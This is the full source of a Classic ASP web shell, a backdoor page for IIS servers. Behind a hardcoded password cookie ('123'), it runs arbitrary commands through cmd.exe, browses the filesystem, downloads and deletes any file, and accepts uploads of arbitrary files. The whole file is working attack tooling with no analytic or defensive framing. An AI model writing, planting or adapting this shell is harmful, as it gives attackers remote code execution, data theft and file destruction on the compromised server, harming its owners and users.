<%@ Language=VBScript %>
<%
Const PASSWORD = "123"
Dim output : output = ""

' ===================== LOGOUT =====================
If Request("logout") = "1" Then
    Response.Cookies("auth") = ""
    Response.Cookies("auth").Expires = DateAdd("d", -1, Now)
    Response.Redirect Request.ServerVariables("SCRIPT_NAME")
    Response.End
End If

' ===================== AUTHENTICATION =====================
Dim auth
auth = Request.Cookies("auth")
If auth <> PASSWORD Then
    Response.Write "<form method='post'><input type='password' name='auth'/><input type='submit' value='Login'/></form>"
   
    If Request.Form("auth") = PASSWORD Then
        Response.Cookies("auth") = PASSWORD
        Response.Cookies("auth").Expires = DateAdd("d", 7, Now)
        Response.Redirect Request.ServerVariables("SCRIPT_NAME")
    End If
    Response.End
End If

' ===================== VARIABLES =====================
Dim path, cmd, download, del
path = Trim(Request("path"))
If path = "" Then path = Server.MapPath(".")
cmd = Request("cmd")
download = Request("download")
del = Request("delete")

' ===================== DELETE FILE =====================
If del <> "" Then
    On Error Resume Next
    Dim fso
    Set fso = Server.CreateObject("Scripting.FileSystemObject")
    Dim fileToDel : fileToDel = path & "\" & del
    If fso.FileExists(fileToDel) Then
        fso.DeleteFile fileToDel
        output = "File deleted: " & del
    Else
        output = "File not found: " & del
    End If
    If Err.Number <> 0 Then output = "Delete Error: " & Err.Description
    On Error GoTo 0
End If

' ===================== COMMAND EXECUTION =====================
If cmd <> "" Then
    On Error Resume Next
    Dim WShell, exec
    Set WShell = Server.CreateObject("WScript.Shell")
    Set exec = WShell.Exec("cmd.exe /c " & cmd)
    output = exec.StdOut.ReadAll & exec.StdErr.ReadAll
    If Err.Number <> 0 Then output = "Cmd Error: " & Err.Description
    On Error GoTo 0
End If

' ===================== DOWNLOAD =====================
If download <> "" Then
    Dim stream
    Set stream = Server.CreateObject("ADODB.Stream")
    stream.Type = 1
    stream.Open
    stream.LoadFromFile download
    Response.ContentType = "application/octet-stream"
    Response.AddHeader "Content-Disposition", "attachment; filename=" & Mid(download, InStrRev(download,"\")+1)
    Response.BinaryWrite stream.Read
    stream.Close
    Set stream = Nothing
    Response.End
End If

' ===================== IMPROVED UPLOAD HANDLER =====================
If Request.TotalBytes > 0 Then
    On Error Resume Next
    
    Dim byteArray, totalBytes, boundary, pos, fileName, fileContent, savePath
    totalBytes = Request.TotalBytes
    byteArray = Request.BinaryRead(totalBytes)
    
    ' Convert to string for parsing headers only
    Dim rawData
    rawData = BytesToStr(byteArray)
    
    ' Extract boundary
    boundary = Mid(Request.ServerVariables("CONTENT_TYPE"), InStr(Request.ServerVariables("CONTENT_TYPE"), "boundary=") + 9)
    boundary = "--" & boundary
    
    ' Find filename
    Dim fnStart, fnEnd
    fnStart = InStr(rawData, "filename=""") + 10
    If fnStart > 10 Then
        fnEnd = InStr(fnStart, rawData, """")
        fileName = Mid(rawData, fnStart, fnEnd - fnStart)
        
        ' Clean path from filename
        If InStr(fileName, "\") > 0 Then fileName = Mid(fileName, InStrRev(fileName, "\") + 1)
        If InStr(fileName, "/") > 0 Then fileName = Mid(fileName, InStrRev(fileName, "/") + 1)
        
        If Len(fileName) > 0 Then
            ' Find start of file content (after headers + double CRLF)
            Dim contentStartPos
            contentStartPos = InStr(rawData, vbCrLf & vbCrLf) + 4
            
            ' Find end of file content (before next boundary)
            Dim contentEndPos
            contentEndPos = InStr(contentStartPos, rawData, vbCrLf & boundary)
            
            If contentEndPos = 0 Then
                contentEndPos = InStr(contentStartPos, rawData, boundary)
            End If
            
            If contentEndPos > contentStartPos Then
                ' Extract pure binary content
                Dim contentLen
                contentLen = contentEndPos - contentStartPos
                
                ' Create stream and write only the file bytes
                Dim ado
                Set ado = Server.CreateObject("ADODB.Stream")
                ado.Type = 1 ' adTypeBinary
                ado.Open
                
                ' Write the exact binary portion
                ado.Write MidB(byteArray, contentStartPos, contentLen)
                
                savePath = path & "\" & fileName
                ado.SaveToFile savePath, 2 ' adSaveCreateOverWrite
                ado.Close
                Set ado = Nothing
                
                If Err.Number = 0 Then
                    output = "Upload successful → " & fileName & " (" & contentLen & " bytes)"
                Else
                    output = "Save Error: " & Err.Description
                End If
            Else
                output = "Could not locate file content boundaries"
            End If
        Else
            output = "Empty filename"
        End If
    Else
        output = "No file found in request"
    End If
    
    On Error GoTo 0
End If

' Helper: Binary to String (only for header parsing)
Function BytesToStr(bytes)
    Dim stm
    Set stm = Server.CreateObject("ADODB.Stream")
    stm.Type = 1
    stm.Open
    stm.Write bytes
    stm.Position = 0
    stm.Type = 2
    stm.Charset = "iso-8859-1"
    BytesToStr = stm.ReadText
    stm.Close
    Set stm = Nothing
End Function
%>
<html>
<head>
    <title>Classic ASP Web Shell</title>
    <style>body{font-family:monospace;}</style>
</head>
<body>
    <h2>Classic ASP Web Shell 
        <a href="?logout=1" style="float:right; color:red; font-size:14px;">[Logout]</a>
    </h2>
   
    <form method="get">
        Path: <input type="text" name="path" value="<%=Server.HTMLEncode(path)%>" style="width:500px"/>
        <input type="submit" value="Browse"/>
    </form>
    <form method="get">
        Command: <input type="text" name="cmd" style="width:500px"/>
        <input type="submit" value="Run"/>
    </form>
    
    <form method="post" enctype="multipart/form-data">
        Upload: <input type="file" name="file"/>
        <input type="submit" value="Upload"/>
        <input type="hidden" name="path" value="<%=Server.HTMLEncode(path)%>"/>
    </form>
    
    <hr>
    <pre><%=Server.HTMLEncode(output)%></pre>
    <%= ListFiles(path) %>
</body>
</html>
<%
Function ListFiles(p)
    Dim html : html = "<h3>Index of " & Server.HTMLEncode(p) & "</h3><ul>"
    Dim fso, folder, item
   
    On Error Resume Next
    Set fso = Server.CreateObject("Scripting.FileSystemObject")
   
    If fso.FolderExists(p) Then
        Set folder = fso.GetFolder(p)
       
        For Each item In folder.SubFolders
            html = html & "<li><a href='?path=" & Server.URLEncode(item.Path) & "'><b>[" & Server.HTMLEncode(item.Name) & "]</b></a></li>"
        Next
       
        For Each item In folder.Files
            html = html & "<li>" & Server.HTMLEncode(item.Name) & " (" & item.Size & " bytes) - " & _
                         "<a href='?download=" & Server.URLEncode(item.Path) & "'>[Download]</a> | " & _
                         "<a href='?delete=" & Server.URLEncode(item.Name) & "&path=" & Server.URLEncode(p) & "'>[Delete]</a></li>"
        Next
    Else
        html = html & "<li style='color:red'>Path not found!</li>"
    End If
   
    html = html & "</ul>"
    ListFiles = html
    On Error GoTo 0
End Function
%>
